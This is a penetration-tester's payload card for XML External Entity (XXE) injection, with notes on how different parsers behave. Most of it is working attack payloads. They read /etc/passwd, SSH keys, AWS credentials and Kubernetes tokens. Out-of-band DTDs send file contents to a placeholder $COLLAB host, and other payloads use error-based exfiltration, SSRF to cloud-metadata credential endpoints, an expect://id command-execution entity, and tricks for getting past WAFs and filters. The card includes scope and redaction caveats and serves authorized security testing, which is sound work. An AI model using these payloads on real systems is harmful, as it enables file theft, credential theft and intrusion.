# Payload Card — XXE (XML External Entity Injection)

> **Use with:** [vulns/07-xxe.md](../vulns/07-xxe.md) · [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) · **Safety:** XXE can read local files/SSRF. Use harmless files (`/etc/hostname`) and your own `$COLLAB` callbacks first; never read real user data/credentials beyond authorized minimal proof; no SSRF to internal services beyond scope.

---

## 0. Quick workflow

```text
1. Find XML parsers: content-type application/xml / text/xml, SOAP, SVG, DOCX/XLSX/ODT (zip XML), RSS/Atom, 
   SAML, sitemaps, config import, XML-RPC, WebDAV, SOAP APIs, SVG/image uploads, PDF generators
2. Baseline: send well-formed XML; try invalid XML to see if parser errors reflect (namespace, version, DTD support)
3. In-band file read: external entity to /etc/hostname (harmless) referenced in a reflected field/element → 
   response contains file content (file exists + reflected = classic XXE)
4. If not reflected directly: error-based, OOB (external DTD/parameter entity callback to $COLLAB), or 
   blind time-based (less common)
5. SSRF via external entity: http://169.254.169.254/... → cloud metadata chain ([01])
6. Advanced: parameter entities + external DTD for filtered/out-of-band exfil, PHP expect/zip/phar wrappers (rare)
7. Test XXE in all formats: JSON→XML content-type switching, SVG upload, SOAP, SAML, office docs
```

---

## 1. Baseline probes

```xml
<?xml version="1.0" encoding="UTF-8"?>
<root>
  <name>marker-7f3a</name>
</root>
```

If this works, check whether a DOCTYPE is accepted (parser not hardened):

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY test "xxe-7f3a">
]>
<root>
  <name>&test;</name>
</root>
```

If response shows `xxe-7f3a` where you placed `&test;`, internal entities work → test external entities.

---

## 2. Classic in-band XXE (file read)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<root>
  <name>&xxe;</name>
</root>
```

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [
  <!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<foo>
  <bar>&xxe;</bar>
</foo>
```

**Windows:** `file:///C:/Windows/win.ini`, `file:///C:/inetpub/wwwroot/web.config`, `file:///c:/windows/system32/drivers/etc/hosts`.

**Place `&xxe;` in every reflected element** or multiple elements if unknown: `<name>&xxe;</name>`, `<email>&xxe;</email>`, `<description>&xxe;</description>`, or in attributes `attr="&xxe;"`. Do not use CDATA: entities are not expanded inside CDATA sections.

**Common file targets (authorized/lab only; redact secrets):**

```text
/etc/hostname            (harmless first)
/etc/passwd
/etc/os-release
/proc/self/environ       (env vars; may contain secrets — redact)
/proc/self/cmdline
/etc/nginx/nginx.conf
/etc/apache2/apache2.conf
/var/www/html/index.php
/var/www/html/config.php
/var/www/html/.env
/home/<user>/.ssh/id_rsa
/home/<user>/.aws/credentials
/var/run/secrets/kubernetes.io/serviceaccount/token
C:\Windows\win.ini
C:\inetpub\wwwroot\web.config
C:\inetpub\wwwroot\appsettings.json
```

PHP stream wrappers work in external entities only when external entity loading is permitted by the PHP/libxml configuration (older PHP with `libxml_disable_entity_loader(false)`, an app-installed entity loader, or entity-resolving flags without a blocking loader). `php://filter/convert.base64-encode` is useful for reading PHP source without breaking XML parsing. On PHP 8 with libxml ≥ 2.9, external entity loading is off by default, so this payload fires only when the app opts into entity handling:

```xml
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "php://filter/convert.base64-encode/resource=/var/www/html/config.php">]>
<foo>&xxe;</foo>
```

Java's default URL handlers include `file:`, `jar:`, `netdoc:`, `http:`, and `ftp:`; `gopher:` is not available by default. `netdoc:` and `jar:` are useful for reading files and listing directories when the parser follows Java URLs.

---

## 3. Blind / OOB XXE (external DTD + parameter entities)

Many parsers block direct external general entities in the document or do not reflect output, so use **parameter entities** and an **external DTD**. Host the DTD on a server you control (VPS, ngrok, or a local HTTP server reachable from the target) at `http://$COLLAB/evil.dtd`. Burp Collaborator and Interactsh are excellent for callbacks but are not general file hosts, so use your own listener when the parser must fetch DTD content.

### 3.1 OOB detection (DNS/HTTP callback)

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE root [
  <!ENTITY % remote SYSTEM "http://$COLLAB/xxe.dtd">
  %remote;
]>
<root><name>test</name></root>
```

**`$COLLAB/xxe.dtd` contents:**

```dtd
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://$COLLAB/?x=%file;'>">
%eval;
%exfil;
```

If the parser resolves parameter entities and allows external DTD, you receive a callback with the file content in the query string (URL-encoded/limited characters). Works for `/etc/hostname` (single line, safe chars). For `/etc/passwd` newlines/colons may break URL; often use FTP exfil or error-based/base64 via PHP filter.

### 3.2 Minimal OOB parameter entity (no external DTD file needed if PE in internal subset allowed)

```xml
<!DOCTYPE root [
  <!ENTITY % xxe SYSTEM "http://$COLLAB/xxe">
  %xxe;
]>
<root/>
```

Some parsers disallow parameter entities in internal subset or external DTD loading; test combinations:

```xml
<!DOCTYPE root [
  <!ENTITY % a SYSTEM "file:///etc/hostname">
  <!ENTITY % b "<!ENTITY &#x25; c SYSTEM 'http://$COLLAB/?%a;'>">
  %b; %c;
]>
```

### 3.3 Exfil via FTP/SMB (newline-tolerant)

```dtd
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % dtd SYSTEM "http://$COLLAB/evil.dtd">
%dtd;
```

with an external DTD using an FTP URL containing `%file;`. FTP exfiltration is used when the parser can place file content in an FTP path; newlines in `/etc/passwd` break HTTP query exfiltration, while FTP often tolerates them. Many networks block FTP egress, so also prepare error-based or PHP-filter base64 exfiltration. Use authorized infrastructure only.

### 3.4 Error-based XXE

When parser errors are reflected, force parse error containing file content:

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY % file SYSTEM "file:///etc/passwd">
  <!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///notexist/%file;'>">
  %eval;
  %error;
]>
<root/>
```

Error: `failed to load external entity "file:///notexist/root:x:0:0..."` includes content (if not filtered). For PHP expect wrapper when `expect` extension enabled (rare):

```xml
<!DOCTYPE root [<!ENTITY xxe SYSTEM "expect://id">]>
<root>&xxe;</root>
```

---

## 4. XXE → SSRF → cloud metadata

Use external entity to fetch URLs (if parser resolves external HTTP entities):

```xml
<?xml version="1.0"?>
<!DOCTYPE root [
  <!ENTITY ssrf SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/">
]>
<root>
  <name>&ssrf;</name>
</root>
```

- AWS IMDSv1 works when the entity is reflected. IMDSv2 requires a `PUT /latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds`, then a `GET` with `X-aws-ec2-metadata-token`. XXE cannot set the HTTP method or arbitrary headers, and libxml does not implement `gopher:`, so IMDSv2 is out of reach for a plain XXE. GCP requires `Metadata-Flavor: Google` and Azure requires `Metadata: true`; without a header-injecting proxy or redirect, those endpoints return `403`.
- If response is reflected, you can read metadata text (role name etc.) directly. For credentials chain follow [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) with strict stop points; use PHP filter/XXE base64 if needed.
- Internal HTTP services: SSRF to internal admin/API (read-only proof), Redis via gopher not supported by libxml; HTTP only mostly.
- **XXE → RCE (rare):** the PHP `expect://` extension (when loaded) executes commands. On PHP < 8.0, if libxml follows PHP stream wrappers and the app has a gadget chain, a `phar://` entity can trigger metadata deserialization when the phar stream is opened; PHP 8.0 removed automatic unserialization of phar metadata. Both conditions are required, so treat this as lab-only. Java XSLT `document()` can read files and perform SSRF but does not by itself execute code.

---

## 5. Where else XXE hides (formats/content types)

### 5.1 JSON endpoint accepting XML

```http
POST /api/data HTTP/1.1
Content-Type: application/xml

<?xml version="1.0"?><!DOCTYPE r [<!ENTITY x SYSTEM "file:///etc/hostname">]><r><a>&x;</a></r>
```

Also try `Content-Type: text/xml`, `application/soap+xml`, `application/xhtml+xml`, `image/svg+xml`; JSON bodies converted to XML internally, frameworks that auto-detect XML regardless of Content-Type, and `?format=xml` switches.

### 5.2 SVG upload / rendering

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE svg [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="200" height="200">
  <text x="10" y="20">&xxe;</text>
</svg>
```

When a server renders/thumbnails/converts SVG or processes it (ImageMagick/librsvg/Inkscape/headless browser), XXE may trigger. Modern browsers do not resolve external entities in inline SVG, so XXE is a server-side issue; stored SVG can still cause XSS when rendered inline. For stored XSS via SVG see [chains/05-upload-to-rce.md](../chains/05-upload-to-rce.md).

### 5.3 Office documents (DOCX/XLSX/ODT)

DOCX/XLSX are ZIP archives with XML parts. Test:

```bash
# Extract, modify word/document.xml or xl/workbook.xml (or sharedStrings.xml)
unzip -q report.docx -d docx7f3a
# Add DOCTYPE/entity to word/document.xml and reference &xxe; in a text run; rezip:
cd docx7f3a && zip -qr ../report-xxe.docx .
```

```xml
<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<!DOCTYPE w:document [
  <!ENTITY xxe SYSTEM "file:///etc/hostname">
]>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>&xxe;</w:t></w:r></w:p></w:body>
</w:document>
```

Place in XML parts parsed by server (document.xml, sharedStrings.xml, workbook.xml, header/footer, comments, core.xml) and in SVG/DrawingML images. Servers converting/parsing documents (PDF conversion, text extraction, previews, antivirus metadata) may process XXE. Some libraries reject DTDs; test lab; also OOXML zip slip/formula injection are adjacent.

### 5.4 SAML

SAMLResponse is base64 XML; inject DTD/entity in NameID/AttributeValue (if SP parser resolves DTD; many don't or DTD prohibited). Use callback `$COLLAB` first; also XML Signature Wrapping/XSW (see [bypass/03-auth-logic-bypass.md](../bypass/03-auth-logic-bypass.md)).

### 5.5 SOAP / XML-RPC / WSDL parsing

SOAP requests with `<!DOCTYPE>` in envelope; SOAPAction; XXE in SOAP body → file read/SSRF. Some XML-RPC endpoints accept XML with DTD.

### 5.6 XInclude (when DOCTYPE blocked but XInclude enabled)

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="file:///etc/hostname" parse="text"/>
</root>
```

```xml
<root xmlns:xi="http://www.w3.org/2001/XInclude">
  <xi:include href="http://$COLLAB/xinclude" parse="text"/>
</root>
```

Often needs parser config `XIncludeAware(true)` (Java) or `xinclude` enabled; try when DTD external entities blocked.

### 5.7 XSLT / document()

If app accepts XSLT or transforms XML with user-supplied stylesheet:

```xml
<xsl:stylesheet version="1.0" xmlns:xsl="http://www.w3.org/1999/XSL/Transform">
  <xsl:template match="/">
    <xsl:copy-of select="document('file:///etc/hostname')"/>
  </xsl:template>
</xsl:stylesheet>
```

Also `document('http://$COLLAB/xslt')` → SSRF.

### 5.8 PHP-specific wrappers/expect/phar

- `expect://id` only if expect extension loaded.
- `php://filter/convert.base64-encode/resource=...` in an external entity works in PHP when external entity loading is permitted (older PHP with `libxml_disable_entity_loader(false)`, an app-installed entity loader, or entity-resolving flags without a blocking loader). PHP registers its stream wrappers with libxml, so the filter is applied to the resource. On PHP 8 with libxml ≥ 2.9, external entity loading is off by default, so the entity is not fetched unless the app opts into entity handling.
- `phar://` entity for deserialization only on PHP < 8.0 and only when PHP stream wrappers are followed and a gadget chain exists (lab only).

---

## 6. Filter / defense bypasses

| Defense | Bypass ideas |
|---|---|
| DTD processing disabled | Try XInclude, XSLT `document()`, SVG external refs processed by a renderer, PHP wrappers, SSRF via `<image href>` in SVG, or find another parser (different endpoint/library) without hardening |
| Strips `<!DOCTYPE`/`<!ENTITY` | XML is case-sensitive and does not allow comments inside markup declarations, so `<!DOC/**/TYPE` fails in conforming parsers. Use UTF-16/UTF-7 encodings, parameter entities in an external DTD, or XInclude instead |
| Blocks external entities but allows internal DTD | Internal entity only (no file read); look for parameter entity/error-based; External DTD hosting; SSRF through other parser features |
| WAF blocks `SYSTEM`/`file://`/`http://` | Host the entity declaration in an external DTD and keep only the parameter-entity reference in the request body: `<!ENTITY % dtd SYSTEM "http://$COLLAB/e.dtd">%dtd;`. XML character references are not expanded inside system literals, so `&#x66;ile://` does not work. Parameter entities can build declarations in the DTD, but they cannot substitute inside the quoted system literal itself. UTF-16/UTF-7 encodings may also avoid body filters |
| Blocks response reflection | OOB external DTD/parameter entities/FTP/error-based; blind XXE callback confirms; combine with SSRF |
| Allows DTD but blocks external network | With network egress blocked, use `file://` reads via in-band reflection or error-based/OOB if DNS still resolves; try XInclude and PHP filter wrappers |
| JSON parser only | Content-type switch, XML in JSON string parsed later, SVG/office upload |
| libxml ≥ 2.9 / no external entity loading | External entity loading and entity substitution are disabled by default; still test XInclude, XSLT, other languages/parsers (Java, Python, .NET, older libs), SAML and Office converters, and any app that opts into DTD/entity handling |
| Disables DTD in one endpoint | Find other XML consumers: SOAP legacy, RSS importer, SVG thumbnails, office preview, SAML, report generator, mobile API |

**Encoding:** UTF-16 or UTF-7 payloads can bypass body filters that only inspect UTF-8 signatures:

```bash
# UTF-16 with BOM (the parser detects the encoding)
iconv -f UTF-8 -t UTF-16 payload.xml > payload-utf16.xml
# UTF-16BE without a BOM requires encoding="UTF-16BE" in the XML declaration
# UTF-7 is rare and mostly relevant to legacy .NET parsers
```

**PHP filter chain/XXE hybrid:** `php_filter_chain_generator` targets an `include` sink, while XXE resolution is an XML parser sink, so its iconv chain is not a drop-in XXE payload. Use `php://filter/convert.base64-encode` for source disclosure when PHP stream wrappers are followed.

---

## 7. Detection quick tests by parser/language

| Stack / parser | Typical behavior / notes |
|---|---|
| PHP libxml (DOMDocument/SimpleXML) | With libxml ≥ 2.9 (all PHP 8 builds), entity substitution and external entity loading are disabled by default; XXE appears when the app opts into entity handling (`LIBXML_NOENT`, `LIBXML_DTDLOAD`, `LIBXML_DTDVALID`) or installs an external entity loader without blocking external resources. PHP < 8.0 apps that call `libxml_disable_entity_loader(false)` are vulnerable when using those flags. PHP 8.4 adds `LIBXML_NO_XXE` to block XXE explicitly. `php://filter` entities work only when external entity loading is permitted |
| Java (`DocumentBuilderFactory`, SAX, DOM4J, XStream) | Historically vulnerable by default; harden with `disallow-doctype-decl`, `FEATURE_SECURE_PROCESSING`, and external-access restrictions (secure processing alone is not a portable replacement for access restrictions). XInclude/XSLT `document()` are often enabled separately; default URL handlers include `jar:` and `netdoc:` |
| .NET (`XmlDocument`, `XmlReader`) | In .NET Framework 4.5.2+ and modern .NET, `XmlDocument.XmlResolver` defaults to null and `XmlReaderSettings.DtdProcessing` defaults to `Prohibit`, so default parsing is not vulnerable. XXE appears when code sets an `XmlUrlResolver`, sets `DtdProcessing.Parse`, or uses older framework defaults; test the exact runtime |
| Python (`lxml`, stdlib XML) | `lxml` resolves entities by default (`resolve_entities=True`) and has historically been vulnerable to local file XXE; restrict with `resolve_entities=False`, `no_network=True`, and `defusedxml`. Stdlib `xml.etree.ElementTree` does not resolve external entities; `xml.sax`/`minidom`/`pulldom` rely on expat handlers and generally do not fetch external entities unless configured to. `defusedxml` blocks DTD/entity processing |
| Node (`libxmljs`, `xml2js`, `sax`) | `libxmljs` was vulnerable historically with `noent: true`; behavior depends on the bundled libxml2 and parser options. `xml2js` (sax) does not resolve external entities. Test the exact library/options |
| Ruby (Nokogiri) | Modern Nokogiri disables network access (`NONET`) and does not resolve external entities by default; older versions or explicit `NOENT`/`DTDLOAD` parse options can be vulnerable. Test the installed version and parse options |
| Go (`encoding/xml`) | No external entity resolution by default (safe); custom XML libraries vary |
| XInclude | Often enabled in Java/.NET XML pipelines; try `<xi:include>` |

Always confirm on the exact stack/version in a local lab; don't assume.

---

## 8. Proving impact safely

- **XXE confirmed:** harmless local file content (`/etc/hostname`) reflected in response or OOB callback with benign file content; raw XML request + response/OOB log; exact endpoint/content-type.
- **Blind XXE:** OOB callback to `$COLLAB` (DNS/HTTP) via external DTD/parameter entity; state blind (no data returned yet) and impact potential (SSRF/file read on parser with different content). If possible show exfil of harmless `/etc/hostname` in callback query.
- **SSRF via XXE:** callback/internal read-only response; metadata chain only per [chains/01](../chains/01-ssrf-to-cloud.md) with redaction/stop points.
- **No sensitive data:** don't dump `/etc/passwd` fully in report; show first lines redacted; no secrets; no real user data. Clean up any uploaded files/test data.
- **Remediation reminder:** disable DTD/external entities in parser config, use safe parsers/schemas, patch libraries, allowlist XML input formats/size, network egress controls; WAF not sufficient.

---

## 9. References

- [vulns/07-xxe.md](../vulns/07-xxe.md) — full XXE guide
- [chains/01-ssrf-to-cloud.md](../chains/01-ssrf-to-cloud.md) — server-side request → cloud
- [payloads/ssrf.md](ssrf.md), [payloads/lfi.md](lfi.md)
- PortSwigger Web Security Academy XXE labs (file retrieval, SSRF via XXE, blind XXE external DTD, error-based, XInclude, repurposing local DTD); PayloadsAllTheThings XXE Injection; OWASP XXE Prevention Cheat Sheet; CWE-611.
- OWASP XML External Entity Prevention Cheat Sheet (per language parser configs).
